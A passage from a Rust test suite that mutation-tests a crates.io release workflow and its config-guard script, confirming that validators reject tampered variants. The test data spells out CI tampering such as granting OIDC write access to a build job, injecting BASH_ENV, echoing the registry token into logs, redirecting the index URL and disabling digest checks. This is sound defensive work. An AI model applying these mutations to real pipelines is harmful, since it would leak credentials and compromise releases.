                "            cargo package --list -p \"${RELEASE_CRATE}\" --locked\n",
                "            cargo package -p \"${RELEASE_CRATE}\" --locked\n",
            ),
        ),
    ] {
        assert_ne!(m, src, "{label}");
        assert_check_rejects(check_verify_build_code, &m, reason, label);
        assert_rejected_text(&m, label);
    }
    // dry-run を guard・`--list` より前へ動かす（dry-run が最後のステップでなくなる）。
    let (dry, without) = take_step(&src, "verify", VERIFY_DRY_RUN_NAME_LINE);
    for anchor in [
        list_line,
        "      - name: \"guard: crates.io 既公開バージョンの検証\"\n",
    ] {
        let m = insert_before_in_job(
            &without,
            "verify",
            anchor,
            &format!("{}\n\n", dry.trim_end()),
        );
        assert_check_rejects(
            check_verify_build_code,
            &m,
            "最後の dry-run のステップ 1 つだけ",
            anchor,
        );
        assert_rejected_text(&m, anchor);
    }
    // verify に `needs` を戻す（package の値を使う形）も拒否する。
    let m = replace_in_job(
        &src,
        "verify",
        "    runs-on: ubuntu-latest\n",
        "    needs: package\n    runs-on: ubuntu-latest\n",
    );
    assert_check_rejects(
        check_verify_build_code,
        &m,
        "verify が `needs` を持つ",
        "needs",
    );
    assert_rejected_text(&m, "verify の needs");
}

#[test]
fn mutation_adding_id_token_to_build_is_rejected() {
    // 理由（codex round 8 の P1）: build は依存のビルドコードを実行するため、OIDC 権限を持たせない
    // （`contents: read` の 1 行に固定）。`id-token: write` を足すと、ビルドコードが crates.io の短期トークンを
    // 取得できてしまう。
    let src = read_release_workflow();
    let from = "    permissions:\n      contents: read\n    env:\n";
    let (ba, bb) = raw_job_range(&src, "build");
    assert_eq!(src[ba..bb].matches(from).count(), 1);
    for (to, reason) in [
        (
            "    permissions:\n      contents: read\n      id-token: write\n    env:\n",
            "`build` に `id-token`",
        ),
        (
            "    permissions:\n      id-token: write\n    env:\n",
            "`build` に `id-token`",
        ),
        (
            "    permissions: write-all\n    env:\n",
            "build の `permissions` が不正",
        ),
        ("    env:\n", "build の `permissions` が不正"),
    ] {
        let m = replace_in_job(&src, "build", from, to);
        assert_check_rejects(check_permissions_scope, &m, reason, to);
        assert_rejected_text(&m, to);
    }
}

#[test]
fn mutation_build_job_level_keys_are_rejected() {
    // 理由（codex round 8 の P1）: build は package の値だけを受け取り（`needs: package`）、環境の保護を通らず、
    // 条件付き実行にせず、ジョブ出力を持たない。
    let src = read_release_workflow();
    for (from, to, reason) in [
        ("    needs: package\n", "", "`needs: package` ちょうど 1 つ"),
        (
            "    needs: package\n",
            "    needs: [package, verify]\n",
            "`needs: package` ちょうど 1 つ",
        ),
        (
            "    needs: package\n",
            "    needs: package\n    environment: crates-io-release\n",
            "build ジョブ直下に `environment",
        ),
        (
            "    needs: package\n",
            "    needs: package\n    if: ${{ inputs.mode == 'publish' }}\n",
            "build ジョブ直下に `if",
        ),
    ] {
        let m = replace_in_job(&src, "build", from, to);
        assert_ne!(m, src, "{to}");
        assert_check_rejects(check_build_job, &m, reason, to);
        assert_rejected_text(&m, to);
    }
    // ヘッダの値の変更・env の追加は全文固定が拒否する。
    for (from, to) in [
        ("    timeout-minutes: 30\n", "    timeout-minutes: 360\n"),
        (
            "      RELEASE_CRATE: ${{ inputs.crate }}\n",
            "      RELEASE_CRATE: ${{ inputs.crate }}\n      BASH_ENV: ./x.sh\n",
        ),
    ] {
        let m = replace_in_job(&src, "build", from, to);
        assert_check_rejects(check_build_header, &m, "build ジョブのヘッダ", to);
    }
    // ステップの追加・本体の変更・可変参照の action も拒否する。
    let m = insert_before_in_job(
        &src,
        "build",
        BUILD_COMPILE_NAME_LINE,
        "      - name: tamper\n        run: echo x >> \"$GITHUB_PATH\"\n\n",
    );
    assert_check_rejects(
        check_build_steps,
        &m,
        "build のステップ名の並びが許可リストと一致しない",
        "途中への追加",
    );
    let m = replace_in_job(
        &src,
        "build",
        "uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
        "uses: actions/checkout@v7",
    );
    let e = check_build_pinned_uses(&m).expect_err("build の可変参照");
    assert!(
        e.contains("build の") && e.contains("40 桁 SHA 固定でない"),
        "{e}"
    );
    assert_rejected_text(&m, "build の可変参照");
}

#[test]
fn mutation_publish_needs_without_build_is_rejected() {
    // 理由（codex round 8 の P1）: build（照合済みパッケージの検証ビルド）と verify（dry-run）の両方の成功を
    // 公開の条件にする。`needs` から build を外すと、検証ビルドが失敗しても公開へ進む。
    let src = read_release_workflow();
    let from = "    needs: [package, build, verify]\n";
    assert_eq!(src.matches(from).count(), 1);
    for to in [
        "    needs: [package, verify]\n",
        "    needs: [build, verify]\n",
        "    needs: [package, build]\n",
        "    needs: [package, verify, build]\n",
        "",
    ] {
        let m = src.replacen(from, to, 1);
        let Jobs { publish, .. } = jobs(&m).expect("範囲");
        let e = check_publish_extras(&publish).expect_err(to);
        assert!(e.contains("needs: [package, build, verify]"), "{to}: {e}");
        assert_rejected_text(&m, to);
    }
}

#[test]
fn mutation_removing_published_digest_step_is_rejected() {
    // 理由（codex round 8 の P1）: 公開と事後照合のステップを消すと公開そのものが無くなり、照合だけを消す形は
    // 下の変異（照合を別のステップへ戻す形・比較の無効化）で拒否する。ステップの削除は名前の検査で拒否する。
    let src = read_release_workflow();
    let (step, m) = take_step(&src, "publish", PUBLISH_STEP_NAME_LINE);
    assert!(step.contains("cksum"));
    assert_check_rejects(
        check_published_digest,
        &m,
        "公開と事後照合のステップが無い",
        "削除",
    );
    assert_rejected_text(&m, "公開と事後照合のステップの削除");
}

/// 公開と事後照合を 2 つのステップへ分けた形（codex round 10 の P1 より前の形）。`cargo_name` は公開の
/// ステップの名前、`post_name` は照合のステップの名前。公開のステップは env にトークンと `CARGO_TARGET_DIR`、
/// run に素の `cargo publish` を持ち、照合のステップは残りの env と、`cargo publish` の 5 行と `unset` を
/// 除いた run を持つ。
fn split_publish_step(src: &str, cargo_name: &str, post_name: &str) -> String {
    let (a, b) = step_range_in_job(src, "publish", PUBLISH_STEP_NAME_LINE);
    let merged = &src[a..b];
    let rc_block = "          if timeout --kill-after=30s 600s cargo publish -p \"${RELEASE_CRATE}\" --locked --no-verify; then\n            publish_rc=0\n          else\n            publish_rc=$?\n          fi\n          unset CARGO_REGISTRY_TOKEN\n";
    assert_eq!(merged.matches(rc_block).count(), 1);
    let target = "          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-target\n";
    let post = merged
        .replacen(
            PUBLISH_STEP_NAME_LINE,
            &format!("      - name: {post_name}\n"),
            1,
        )
        .replacen(TOKEN_ENV, "", 1)
        .replacen(target, "", 1)
        .replacen(rc_block, "          publish_rc=0\n", 1);
    let cargo = format!(
        "      - name: {cargo_name}\n        env:\n{TOKEN_ENV}{target}        run: |\n          set -euo pipefail\n          cargo publish -p \"${{RELEASE_CRATE}}\" --locked --no-verify\n\n"
    );
    format!("{}{cargo}{post}{}", &src[..a], &src[b..])
}

#[test]
fn mutation_splitting_publish_and_postcheck_into_two_steps_is_rejected() {
    // 理由（codex round 10 の P1）: 照合を別のステップへ戻すと、アップロード後の通信エラーで `cargo publish` が
    // 非 0 で終わったとき、GitHub Actions が照合のステップを既定でスキップし、公開されたかどうかも、送った
    // バイト列が照合済みかどうかも確かめないまま残る。旧来の名前で分ける形と、照合側にだけ統合後の名前を
    // 残す形の両方を、個別検査（位置・中身）と全文固定が拒否する。
    let src = read_release_workflow();
    let old_names = split_publish_step(
        &src,
        "\"publish: cargo publish\"",
        "\"publish: 公開物のダイジェストの事後照合\"",
    );
    assert_ne!(old_names, src);
    assert_check_rejects(
        check_published_digest,
        &old_names,
        "公開と事後照合のステップが無い",
        "旧来の名前で分ける",
    );
    assert_check_rejects(
        check_publish_steps,
        &old_names,
        "ステップ名の並びが許可リストと一致しない",
        "旧来の名前で分ける",
    );
    assert_rejected_text(&old_names, "旧来の名前で分ける");
    let kept_name = split_publish_step(&src, "\"publish: cargo publish\"", PUBLISH_STEP_NAME);
    assert_ne!(kept_name, src);
    assert_check_rejects(
        check_published_digest,
        &kept_name,
        "認証の直後で、最後のステップでなければならない",
        "照合側に統合後の名前を残す",
    );
    assert_check_rejects(
        check_publish_command,
        &kept_name,
        "`cargo publish` を含む行が所定の行",
        "照合側に統合後の名前を残す",
    );
    assert_rejected_text(&kept_name, "照合側に統合後の名前を残す");
}

#[test]
fn mutation_moving_published_digest_before_cargo_publish_is_rejected() {
    // 理由（codex round 8 の P1）: 公開より前に照合しても、公開された .crate の cksum はまだ index に無い
    // （照合が成立しない、または公開前の別の版を見る）。ステップ内で再試行のループを `cargo publish` の前へ
    // 移す形を、順序の検査が拒否する。
    let src = read_release_workflow();
    let (a, b) = step_range_in_job(&src, "publish", PUBLISH_STEP_NAME_LINE);
    let step = &src[a..b];
    let loop_start = step
        .find("          published_cksum=\"\"\n")
        .expect("ループの先頭");
    let loop_end =
        step.find("          done\n").expect("ループの終わり") + "          done\n".len();
    let lp = &step[loop_start..loop_end];
    let moved =
        step.replacen(lp, "", 1)
            .replacen(PUBLISH_CMD_LINE, &format!("{lp}{PUBLISH_CMD_LINE}"), 1);
    assert_ne!(moved, step);
    let m = format!("{}{moved}{}", &src[..a], &src[b..]);
    assert_check_rejects(
        check_published_digest,
        &m,
        "公開と事後照合のステップ",
        "ループの前置",
    );
    assert_rejected_text(&m, "ループの前置");
    // 公開と事後照合のステップの後ろに別のステップを足す形も拒否する（最後のステップでなくなる）。
    let m = format!(
        "{}\n\n      - name: tail\n        run: echo\n",
        src.trim_end()
    );
    assert_check_rejects(
        check_published_digest,
        &m,
        "認証の直後で、最後のステップ",
        "後ろへの追加",
    );
    // 認証より前へ移す形も拒否する。
    let (step, without) = take_step(&src, "publish", PUBLISH_STEP_NAME_LINE);
    let step = format!("{}\n\n", step.trim_end());
    for anchor in [AUTH_STEP_NAME_LINE, PUBLISH_DIGEST_NAME_LINE] {
        let m = insert_before_in_job(&without, "publish", anchor, &step);
        assert_ne!(m, src, "{anchor}");
        assert_check_rejects(
            check_published_digest,
            &m,
            "認証の直後で、最後のステップ",
            anchor,
        );
        assert_rejected_text(&m, anchor);
    }
}

#[test]
fn mutation_disabling_published_digest_comparison_is_rejected() {
    // 理由（codex round 8 の P1）: 比較・形式確認・版の未出現の停止を無効化すると、公開物が照合済みの値と
    // 違っても run が成功する。比較の変異・失敗経路の削除・再試行の上限の撤廃を、個別検査が拒否する。
    let src = read_release_workflow();
    let cmp = "          if [ \"${published_cksum}\" != \"${EXPECTED_CRATE_SHA256}\" ]; then\n";
    assert_eq!(src.matches(cmp).count(), 1);
    for to in [
        "          if false; then\n",
        "          if [ \"${published_cksum}\" = \"${EXPECTED_CRATE_SHA256}\" ]; then\n",
        "          if [ \"${published_cksum}\" != \"${published_cksum}\" ]; then\n",
        "          if [ \"${EXPECTED_CRATE_SHA256}\" != \"${EXPECTED_CRATE_SHA256}\" ]; then\n",
    ] {
        let m = replace_in_job(&src, "publish", cmp, to);
        assert_check_rejects(check_published_digest, &m, "公開と事後照合のステップ", to);
        assert_rejected_text(&m, to);
    }
    // 比較ブロック全体を消す（一致時のログ行だけを残す）。
    let (pa, _) = raw_job_range(&src, "publish");
    let a = pa + src[pa..].find(cmp).unwrap();
    let end = "          fi\n          echo \"release-published-cksum=${published_cksum}\"\n";
    let b = a + src[a..].find(end).unwrap() + "          fi\n".len();
    let m = format!("{}{}", &src[..a], &src[b..]);
    assert_check_rejects(
        check_published_digest,
        &m,
        "公開と事後照合のステップ",
        "比較ブロックの削除",
    );
    assert_rejected_text(&m, "比較ブロックの削除");
    // 失敗経路・上限・抽出の変異。
    for (from, to) in [
        // 未出現で止まらない。
        (
            "          if [ -z \"${published_cksum}\" ]; then\n",
            "          if false; then\n",
        ),
        // cksum の形式確認を外す。
        (
            "          if [[ ! \"${published_cksum}\" =~ ^[0-9a-f]{64}$ ]]; then\n",
            "          if false; then\n",
        ),
        // 再試行の上限を外す。
        (
            "          while [ \"${attempt}\" -le 15 ]; do\n",
            "          while true; do\n",
        ),
        // 別の版の cksum を取る。
        (
            "'[.[] | select(.vers == $v)]",
            "'[.[] | select(.vers != $v)]",
        ),
        // 重複レコードを許す（codex round 16 の P1）。
        (
            "elif length == 1 and",
            "elif length >= 1 and",
        ),
        // cksum の桁数の検査を外す。
        (
            "(.[0].cksum | length) == 64 and ",
            "",
        ),
        // 期待値の形式確認を外す。
        (
            "          if [[ ! \"${EXPECTED_CRATE_SHA256}\" =~ ^[0-9a-f]{64}$ ]]; then\n            echo \"::error::the package digest from the package job is missing or malformed.\"\n            exit 1\n          fi\n          CRATE=",
            "          CRATE=",
        ),
        // 失敗を成功で終える。
        (
            "            echo \"::error::published package digest mismatch: the crates.io index cksum for this version differs from the package job digest. The publish cannot be undone; the crate owner must decide whether to yank this version.\"\n            exit 1\n",
            "            echo \"::error::published package digest mismatch: the crates.io index cksum for this version differs from the package job digest. The publish cannot be undone; the crate owner must decide whether to yank this version.\"\n            exit 0\n",
        ),
        // 別の index（URL の計算の差し替え）。
        (
            "          URL=\"https://index.crates.io/${INDEX_PATH}\"\n          INDEX_BODY_FILE=\"$(mktemp \"${RUNNER_TEMP:?}/release-published-index",
            "          URL=\"https://example.invalid/${INDEX_PATH}\"\n          INDEX_BODY_FILE=\"$(mktemp \"${RUNNER_TEMP:?}/release-published-index",
        ),
        // ::error:: 行へ版を展開する。
        (
            "within the retry limit.",
            "within the retry limit (${RELEASE_VERSION}).",
        ),
    ] {
        let m = replace_in_job(&src, "publish", from, to);
        assert_ne!(m, src, "{to}");
        assert_check_rejects(check_published_digest, &m, "公開と事後照合のステップ", to);
        assert_rejected_text(&m, to);
    }
}

#[test]
fn mutation_published_digest_step_handling_token_is_rejected() {
    // 理由（codex round 8・round 10 の P1）: 公開と事後照合のステップはトークンを env の 1 行で受け、
    // `cargo publish` の直後に `unset` する。トークン（`CARGO_REGISTRY_TOKEN`・認証ステップの出力）を別の名前で
    // 足す・`unset` の後ろで再び参照する・curl・jq の実行環境へ広げる形と、トークン以外の env の追加を拒否する。
    let src = read_release_workflow();
    let env_head = "          RELEASE_VERSION: ${{ inputs.version }}\n          EXPECTED_CRATE_SHA256: ${{ needs.package.outputs.crate_sha256 }}\n";
    assert_eq!(src.matches(env_head).count(), 1);
    for extra in [
        "          CARGO_REGISTRY_TOKEN: ${{ steps.auth.outputs.token }}\n",
        "          T: ${{ steps.auth.outputs.token }}\n",
    ] {
        let m = replace_in_job(&src, "publish", env_head, &format!("{env_head}{extra}"));
        assert_check_rejects(check_published_digest, &m, "`env` が", extra);
        assert_rejected_text(&m, extra);
    }
    // `unset` の後ろで再び参照する（curl へ渡す・ログへ出す・認証出力を直接展開する）。
    for extra in [
        "          echo \"${CARGO_REGISTRY_TOKEN}\"\n",
        "          export CARGO_REGISTRY_TOKEN=x\n",
        "          echo \"${{ steps.auth.outputs.token }}\"\n",
    ] {
        let m = replace_in_job(
            &src,
            "publish",
            "          echo \"release-published-cksum=${published_cksum}\"\n",
            &format!("          echo \"release-published-cksum=${{published_cksum}}\"\n{extra}"),
        );
        assert_ne!(m, src, "{extra}");
        assert_check_rejects(
            check_published_digest,
            &m,
            "トークンを `unset` の 1 行以外で扱っている",
            extra,
        );
        assert_rejected_text(&m, extra);
    }
    // トークン以外の env の追加（`BASH_ENV` 等）も拒否する。
    let m = replace_in_job(
        &src,
        "publish",
        env_head,
        &format!("{env_head}          BASH_ENV: ./x.sh\n"),
    );
    assert_check_rejects(check_published_digest, &m, "`env` が", "env の追加");
    assert_rejected_text(&m, "env の追加");
}

#[test]
fn mutation_extracting_a_different_file_is_rejected() {
    // 理由: 照合したファイル（`crates[0]`）と別のファイルを展開すると、検証ビルドの入力がダイジェストと
    // 結び付かない。展開元の差し替え・`crates` の再代入・展開先の再利用を個別検査が理由付きで拒否する。
    let src = read_release_workflow();
    let tar = "          tar -xzf \"${crates[0]}\" -C \"${extract_dir}\"\n";
    for (to, reason) in [
        (
            "          tar -xzf \"${CARGO_TARGET_DIR}/package/other.crate\" -C \"${extract_dir}\"\n",
            "tar -xzf",
        ),
        (
            "          tar -xzf \"${crates[1]}\" -C \"${extract_dir}\"\n",
            "tar -xzf",
        ),
        (
            "          crates=( \"${RUNNER_TEMP}/other.crate\" )\n          tar -xzf \"${crates[0]}\" -C \"${extract_dir}\"\n",
            "`crates=` が 1 回でない",
        ),
        (
            "          crates[0]=\"${RUNNER_TEMP}/other.crate\"\n          tar -xzf \"${crates[0]}\" -C \"${extract_dir}\"\n",
            "`crates[0]=` が 0 回でない",
        ),
        (
            "          tar -xzf \"${crates[0]}\" -C \"${extract_dir}\"\n          tar -xzf \"${RUNNER_TEMP}/x.crate\" -C \"${extract_dir}\"\n",
            "`tar ` が 1 回でない",
        ),
    ] {
        let m = replace_in_job(&src, "build", tar, to);
        assert_check_rejects(check_digest_binding, &m, reason, to);
        assert_rejected_text(&m, to);
    }
    // 展開先の既存の再利用（存在確認を外す・`mkdir -p`）と削除（`rm -rf`）。
    for (from, to, reason) in [
        (
            "          mkdir -- \"${extract_dir}\"\n",
            "          mkdir -p -- \"${extract_dir}\"\n",
            "mkdir -- ",
        ),
        (
            "          mkdir -- \"${extract_dir}\"\n",
            "          rm -rf \"${extract_dir}\"\n          mkdir -- \"${extract_dir}\"\n",
            "`rm ` が 0 回でない",
        ),
        (
            "          if [ -e \"${extract_dir}\" ] || [ -L \"${extract_dir}\" ]; then\n",
            "          if false; then\n",
            "if [ -e \"${extract_dir}\" ]",
        ),
    ] {
        let m = replace_in_job(&src, "build", from, to);
        assert_check_rejects(check_digest_binding, &m, reason, to);
    }
    // 照合より前に展開する（展開してから照合する）形も、順序の検査が拒否する。
    let (a, b) = step_range_in_job(&src, "build", BUILD_EXTRACT_NAME_LINE);
    let step = &src[a..b];
    let moved = step
        .replacen(tar, "", 1)
        .replacen(
            "          cargo package -p \"${RELEASE_CRATE}\" --locked --no-verify\n          crates=( \"${CARGO_TARGET_DIR}/package/${RELEASE_CRATE}-\"[0-9]*.crate )\n",
            &format!("          cargo package -p \"${{RELEASE_CRATE}}\" --locked --no-verify\n          crates=( \"${{CARGO_TARGET_DIR}}/package/${{RELEASE_CRATE}}-\"[0-9]*.crate )\n          extract_dir=\"${{RUNNER_TEMP}}/x\"\n{tar}"),
            1,
        );
    assert_ne!(moved, step);
    let m = format!("{}{moved}{}", &src[..a], &src[b..]);
    assert!(check_digest_binding(&m).is_err(), "照合前の展開");
}

#[test]
fn mutation_removing_read_only_chmod_is_rejected() {
    // 理由: 展開先を読み取り専用にしないと、検証ビルドが展開した木を書き換えても気づけない
    // （同じユーザーのコードは属性を戻せるため完全な防止ではないが、偶発的な書き換えを止める）。
    let src = read_release_workflow();
    let line = "          chmod -R a-w \"${extract_dir}\"\n";
    assert_eq!(src.matches(line).count(), 1);
    for to in [
        "",
        "          chmod -R u+w \"${extract_dir}\"\n",
        "          chmod a-w \"${extract_dir}\"\n",
        "          chmod -R a-w \"${RUNNER_TEMP}/other\"\n",
    ] {
        let m = src.replace(line, to);
        assert_check_rejects(check_digest_binding, &m, "chmod -R a-w", to);
        assert_rejected_text(&m, &format!("chmod の変異 `{to}`"));
    }
}

#[test]
fn mutation_build_compile_step_changes_are_rejected() {
    // 理由: 検証ビルドの入力・cwd・target を差し替えると、照合したパッケージをビルドしたことにならない。
    let src = read_release_workflow();
    let cmd = "          cargo build --locked --manifest-path \"${extracted[0]}/Cargo.toml\"\n";
    for to in [
        "          cargo build --locked -p \"${RELEASE_CRATE}\"\n",
        "          cargo build --manifest-path \"${extracted[0]}/Cargo.toml\"\n",
        "          cd \"${extracted[0]}\"\n          cargo build --locked --manifest-path \"${extracted[0]}/Cargo.toml\"\n",
        "          cargo build --locked --manifest-path \"${extracted[0]}/Cargo.toml\"\n          cargo test --locked\n",
    ] {
        let m = replace_in_job(&src, "build", cmd, to);
        assert!(
            check_digest_binding(&m).is_err() || check_build_job(&m).is_err(),
            "{to}"
        );
        assert_rejected_text(&m, to);
    }
    // 展開先を再計算せず別の場所を指す。
    let m = replace_in_job(
        &src,
        "build",
        "          extracted=( \"${RUNNER_TEMP}/fandhe-frontend-release-extract/${RELEASE_CRATE}-\"[0-9]* )\n",
        "          extracted=( \"${GITHUB_WORKSPACE}/crates/x\" )\n",
    );
    assert_check_rejects(check_digest_binding, &m, "extracted=(", "別の場所");
    // `working-directory` の追加。
    let m = replace_in_job(
        &src,
        "build",
        BUILD_COMPILE_NAME_LINE,
        &format!("{BUILD_COMPILE_NAME_LINE}        working-directory: crates\n"),
    );
    assert_check_rejects(check_digest_binding, &m, "working-directory", "cwd");
    // target ディレクトリの共有（dry-run と同じ・runner.temp 外）。
    for to in [
        "          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-target\n",
        "          CARGO_TARGET_DIR: /tmp/x\n",
    ] {
        let m = replace_in_job(
            &src,
            "build",
            "          CARGO_TARGET_DIR: ${{ runner.temp }}/fandhe-frontend-release-verify-build-target\n",
            to,
        );
        assert_check_rejects(check_digest_binding, &m, "`CARGO_TARGET_DIR`", to);
    }
}

#[test]
fn new_step_bodies_are_valid_bash() {
    // 照合・展開・検証ビルド・ダイジェスト・事後照合の run 本文が bash の構文として正しいこと（`bash -n`。
    // 実行はしない。`sha256sum`・`curl`・`jq` の有無やネットワークに依存しない）。
    for body in [
        BUILD_EXTRACT_STEP,
        BUILD_COMPILE_STEP,
        PACKAGE_DIGEST_STEP,
        PUBLISH_DIGEST_STEP,
        PUBLISH_STEP,
    ] {
        let script = guard_script(body).expect("run 本文");
        let status = std::process::Command::new("bash")
            .arg("-n")
            .arg("-c")
            .arg(&script)
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .status()
            .expect("bash を起動できない（スキップせず失敗とする）");
        assert!(status.success(), "bash -n が失敗した: {script}");
    }
}

const CONFIG_GUARD_NAME_LINE: &str = "      - name: \"guard: Cargo と rustup の設定の検査\"\n";
const SETUP_NAME_LINE: &str = "      - name: Setup Rust toolchain\n";
/// 設定ガードを持つジョブ（イシュー #3943・codex round 8 の P1、verify は codex round 9 の P1）。
/// package・build・verify・publish のガード本体は同一。
const CONFIG_GUARD_JOBS: [&str; 4] = ["package", "build", "verify", "publish"];

#[test]
fn config_guard_is_present_in_real_workflow() {
    // 実ファイルが設定検査の個別検査（位置・検査行）を満たす。全文固定とは独立に確認する。
    for job in CONFIG_GUARD_JOBS {
        if let Err(msg) = check_config_guard(&read_release_workflow(), job) {
            panic!("{msg}");
        }
    }
}

#[test]
fn mutation_removing_config_guard_step_is_rejected() {
    // 理由: 検査を消すと、rustup / cargo が未検査の設定を読む（package はダイジェストを確定するジョブ、
    // publish は `id-token: write` を持つジョブ）。
    let src = read_release_workflow();
    for job in CONFIG_GUARD_JOBS {
        let (a, b) = step_range_in_job(&src, job, CONFIG_GUARD_NAME_LINE);
        let mutated = format!("{}{}", &src[..a], &src[b..]);
        assert_rejected_text(&mutated, &format!("{job} の設定検査ステップの削除"));
        assert!(
            check_config_guard(&mutated, job).is_err(),
            "{job}: 個別検査でも拒否されること（全文固定だけに頼らない）"
        );
    }
}

#[test]
fn mutation_moving_config_guard_after_setup_is_rejected() {
    // 理由: Setup（`rustup show`）の後に検査しても、rustup は未検査の設定を既に読んでいる。
    let src = read_release_workflow();
    for job in CONFIG_GUARD_JOBS {
        let (a, b) = step_range_in_job(&src, job, CONFIG_GUARD_NAME_LINE);
        let step = src[a..b].to_string();
        let without = format!("{}{}", &src[..a], &src[b..]);
        let (_, setup_end) = step_range_in_job(&without, job, SETUP_NAME_LINE);
        let mutated = format!("{}{}{}", &without[..setup_end], step, &without[setup_end..]);
        assert_ne!(src, mutated);
        assert_rejected_text(
            &mutated,
            &format!("{job} の設定検査ステップの Setup 後ろへの移動"),
        );
        assert!(
            check_config_guard(&mutated, job).is_err(),
            "{job}: 個別検査でも順序違反として拒否されること"
        );
    }
}

#[test]
fn config_guard_script_is_pinned_regular_file_in_real_repo() {
    // 共通スクリプトの実ファイルが全文固定と一致し、検査行が残り、bash の構文として正しく、git 上で通常ファイルで、
    // パスの各要素が作業ツリーでシンボリックリンクでないこと。
    let script = read_config_guard_script();
    check_config_guard_script_text(&script).unwrap_or_else(|e| panic!("{e}"));
    check_config_guard_script_lines(&script).unwrap_or_else(|e| panic!("{e}"));
    let root = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(|p| p.parent())
        .expect("ワークスペースルート")
        .to_path_buf();
    check_no_symlink_components(&root, CONFIG_GUARD_SCRIPT_PATH).unwrap_or_else(|e| panic!("{e}"));
    let out = std::process::Command::new("git")
        .args(["ls-files", "-s", "--", CONFIG_GUARD_SCRIPT_PATH])
        .current_dir(&root)
        .output()
        .expect("git を起動できない（スキップせず失敗とする）");
    assert!(out.status.success(), "git ls-files が失敗した");
    check_config_guard_git_mode(&String::from_utf8(out.stdout).expect("UTF-8"))
        .unwrap_or_else(|e| panic!("{e}"));
    let status = std::process::Command::new("bash")
        .arg("-n")
        .arg(root.join(CONFIG_GUARD_SCRIPT_PATH))
        .status()
        .expect("bash を起動できない（スキップせず失敗とする）");
    assert!(status.success(), "bash -n が失敗した");
}

#[cfg(unix)]
#[test]
fn config_guard_script_runs_successfully_at_repo_root_and_fails_elsewhere() {
    // 実行する形の確認: リポジトリルートでは成功し、ルート以外（空ディレクトリ）では固定文で止まる（fail-closed）。
    let root = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(|p| p.parent())
        .expect("ワークスペースルート")
        .to_path_buf();
    let script = root.join(CONFIG_GUARD_SCRIPT_PATH);
    let sha = sha256_test_path();
    let ok = std::process::Command::new("bash")
        .arg(&script)
        .current_dir(&root)
        .env_clear()
        .env("PATH", &sha.path)
        .output()
        .expect("bash を起動できない");
    assert!(
        ok.status.success(),
        "ルートで失敗: {}",
        String::from_utf8_lossy(&ok.stdout)
    );
    // 一時ディレクトリは `tool_dir_fixture`（一意な名前・`create_dir`・drop で削除）で作る。
    // アサートが失敗して unwind しても Drop ガードが片付ける。
    let empty = tool_dir_fixture(&[]);
    let ng = std::process::Command::new("bash")
        .arg(&script)
        .current_dir(&empty.0)
        .env_clear()
        .env("PATH", std::env::var("PATH").unwrap_or_default())
        .output()
        .expect("bash を起動できない");
    assert!(!ng.status.success());
    assert!(
        String::from_utf8_lossy(&ng.stdout).contains("run this script from the repository root"),
        "{}",
        String::from_utf8_lossy(&ng.stdout)
    );
}

#[test]
fn mutation_config_guard_script_text_changes_are_rejected_with_reason() {
    // 理由: スクリプトを 1 文字でも変えると、固定値の差し替え・検査の緩和を YAML の変更なしに行える。
    let reason = "本文が固定内容と一致しない";
    for (label, mutated) in [
        (
            "固定値の改変",
            CONFIG_GUARD_SCRIPT.replacen("9ae4080d", "0000000d", 1),
        ),
        (
            "固定値の改変（toolchain）",
            CONFIG_GUARD_SCRIPT.replacen("e5cc0545", "00000045", 1),
        ),
        ("末尾への追記", format!("{CONFIG_GUARD_SCRIPT}true\n")),
        (
            "set の削除",
            CONFIG_GUARD_SCRIPT.replacen("set -euo pipefail\n", "", 1),
        ),
    ] {
        assert_ne!(CONFIG_GUARD_SCRIPT, mutated, "{label}");
        let e = check_config_guard_script_text(&mutated).expect_err(label);
        assert!(e.contains(reason), "{label}: {e}");
    }
}

#[test]
fn mutation_removing_config_guard_check_lines_is_rejected() {
    // 理由: 検査行を 1 つ消すと、その経路（シンボリックリンク・レガシー名・crates 配下・sha256 照合）が素通りになる。
    // スクリプトの検査行の確認（`check_config_guard_script_lines`）と全文固定の両方が拒否する。
    for line in [
        "if [ -L .cargo ] || [ ! -d .cargo ]; then\n",
        "if [ -e .cargo/config ] || [ -L .cargo/config ] || [ -e rust-toolchain ] || [ -L rust-toolchain ]; then\n",
        "if [ -L crates ] || [ ! -d crates ]; then\n",
        "if [ -n \"${nested}\" ]; then\n",
        "if [ \"${actual_toolchain_sha256}\" != \"${expected_toolchain_sha256}\" ]; then\n",
        "  if [ -L \"${f}\" ] || [ ! -f \"${f}\" ]; then\n",
    ] {
        assert_eq!(CONFIG_GUARD_SCRIPT.matches(line).count(), 1, "{line}");
        let mutated = CONFIG_GUARD_SCRIPT.replacen(line, "if false; then\n", 1);
        let e = check_config_guard_script_lines(&mutated).expect_err(line);
        assert!(
            e.contains("設定検査スクリプトに検査行") && e.contains("が無い"),
            "{line}: {e}"
        );
        assert!(check_config_guard_script_text(&mutated).is_err(), "{line}");
    }
    // cargo / rustup を呼ぶ形と、停止（`exit 1`）の削除。
    let mutated = format!("{CONFIG_GUARD_SCRIPT}rustup show\n");
    let e = check_config_guard_script_lines(&mutated).expect_err("rustup");
    assert!(e.contains("cargo / rustup を呼んでいる"), "{e}");
    let mutated = CONFIG_GUARD_SCRIPT.replace("exit 1", "true");
    let e = check_config_guard_script_lines(&mutated).expect_err("exit");
    assert!(e.contains("`exit 1` が"), "{e}");
}

#[test]
fn mutation_config_guard_step_run_line_changes_are_rejected_with_reason() {
    // 理由: `run:` を共通スクリプトの `bash` 呼び出し 1 行から外すと、別のスクリプト・未検査の経路を実行できる
    // （`sh`・`source`・`.` は shebang や起動方法を変え、引数は挙動を変え、`run: |` の複数行は他のコマンドを足せる）。
    let src = read_release_workflow();
    let run = "        run: bash tools/ci/release-config-guard.sh\n";
    for job in CONFIG_GUARD_JOBS {
        for (label, to) in [
            ("別のスクリプト", "        run: bash tools/ci/other.sh\n"),
            (
                "sh で呼ぶ",
                "        run: sh tools/ci/release-config-guard.sh\n",
            ),
            (
                "source で呼ぶ",
                "        run: source tools/ci/release-config-guard.sh\n",
            ),
            (
                "ドットで呼ぶ",
                "        run: . tools/ci/release-config-guard.sh\n",
            ),
            (
                "引数を足す",
                "        run: bash tools/ci/release-config-guard.sh --skip\n",
            ),
            (
                "複数行にする",
